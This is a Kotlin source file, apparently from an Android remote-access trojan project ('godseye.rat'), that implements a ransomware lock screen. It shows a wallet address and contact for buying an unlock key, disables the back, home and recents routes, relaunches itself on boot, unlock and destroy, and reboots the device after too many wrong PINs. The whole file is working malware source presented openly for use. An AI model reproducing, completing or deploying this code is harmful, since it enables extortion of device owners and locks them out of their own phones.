package com.godseye.rat

import android.app.Activity
import android.app.KeyguardManager
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.graphics.Color
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.view.Gravity
import android.view.ViewGroup
import android.view.WindowManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast

/**
 * Ransom lock screen.
 *
 * - Full-screen, always-on-top, home/back/recent disabled.
 * - Prompts for the pin set by the generator / C2.
 * - Shows wallet address + contact info for key purchase.
 * - Exceed max tries -> shutdown device.
 * - Survives reboot: BootReceiver re-launches this immediately on unlock.
 */
class LockActivity : Activity() {

    companion object {
        var tryCount = 0
        var active   = false
    }

    private lateinit var etPin: EditText
    private lateinit var tvInfo: TextView
    private var receiver: BroadcastReceiver? = null

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        active = true
        lockDown()
        buildUi()
        registerUnlockReceiver()
    }

    // ── hard lock ─────────────────────────────────────────────────────

    private fun lockDown() {
        window.addFlags(
            WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
            WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
            WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON or
            WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
            setShowWhenLocked(true)
            setTurnScreenOn(true)
            val km = getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
            km.requestDismissKeyguard(this, null)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            window.attributes.layoutInDisplayCutoutMode =
                WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
        }
    }

    // ── ui ────────────────────────────────────────────────────────────

    private fun buildUi() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#0a0a0a"))
            gravity = Gravity.CENTER
            setPadding(60, 60, 60, 60)
        }

        tvInfo = TextView(this).apply {
            text = "DEVICE LOCKED\n\nEnter unlock key to continue.\n\n" +
                   "Wallet: ${Config.wallet}\n\n" +
                   "Contact: ${Config.contact}\n\n" +
                   "Attempts remaining: ${Config.maxTries - tryCount}"
            setTextColor(Color.WHITE)
            textSize = 16f
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 60)
        }
        root.addView(tvInfo, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT))

        etPin = EditText(this).apply {
            hint = "Enter unlock key"
            inputType = android.text.InputType.TYPE_CLASS_NUMBER or
                        android.text.InputType.TYPE_NUMBER_VARIATION_PASSWORD
            setTextColor(Color.WHITE)
            setHintTextColor(Color.GRAY)
            gravity = Gravity.CENTER
            textSize = 22f
            setPadding(40, 20, 40, 20)
            setBackgroundColor(Color.parseColor("#1a1a1a"))
        }
        root.addView(etPin, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
            bottomMargin = 40
        })

        val btn = Button(this).apply {
            text = "UNLOCK"
            setTextColor(Color.WHITE)
            setBackgroundColor(Color.parseColor("#c62828"))
        }
        btn.setOnClickListener { checkPin() }
        root.addView(btn, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT))

        setContentView(root)
    }

    // ── pin check ─────────────────────────────────────────────────────

    private fun checkPin() {
        val entered = etPin.text.toString().trim()
        if (entered == Config.lockPin && Config.lockPin.isNotBlank()) {
            active = false
            tryCount = 0
            finish()
        } else {
            tryCount++
            val left = Config.maxTries - tryCount
            if (left <= 0) {
                shutdown()
            } else {
                tvInfo.text = "DEVICE LOCKED\n\nWrong key.\n\n" +
                              "Wallet: ${Config.wallet}\n\n" +
                              "Contact: ${Config.contact}\n\n" +
                              "Attempts remaining: $left"
                etPin.text.clear()
                Toast.makeText(this, "Wrong key. $left attempts left.", Toast.LENGTH_SHORT).show()
            }
        }
    }

    // ── shutdown ──────────────────────────────────────────────────────

    private fun shutdown() {
        try {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            pm.reboot(null)
        } catch (_: Throwable) {
            // fallback: lock forever, no more input accepted
            tvInfo.text = "DEVICE LOCKED\n\nToo many attempts.\nReboot to try again."
            etPin.isEnabled = false
        }
    }

    // ── reboot persistence ────────────────────────────────────────────

    private fun registerUnlockReceiver() {
        receiver = object : BroadcastReceiver() {
            override fun onReceive(ctx: Context, intent: Intent) {
                if (intent.action == Intent.ACTION_USER_PRESENT ||
                    intent.action == Intent.ACTION_BOOT_COMPLETED) {
                    // re-launch lock aggressively before anything else
                    val i = Intent(ctx, LockActivity::class.java).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or
                                 Intent.FLAG_ACTIVITY_CLEAR_TOP or
                                 Intent.FLAG_ACTIVITY_SINGLE_TOP)
                    }
                    ctx.startActivity(i)
                }
            }
        }
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_USER_PRESENT)
            addAction(Intent.ACTION_BOOT_COMPLETED)
        }
        registerReceiver(receiver, filter)
    }

    // ── block all escape routes ───────────────────────────────────────

    override fun onBackPressed() {
        // consume — do nothing
    }

    override fun onUserLeaveHint() {
        // user tried home/recent — pull lock back to front immediately
        Handler(Looper.getMainLooper()).postDelayed({
            val i = Intent(this, LockActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            }
            startActivity(i)
        }, 100)
    }

    override fun onDestroy() {
        receiver?.let { unregisterReceiver(it) }
        if (Config.lockPin.isNotBlank() && !active) {
            // pin still set and not unlocked — relaunch
            val i = Intent(this, LockActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivity(i)
        }
        super.onDestroy()
    }
}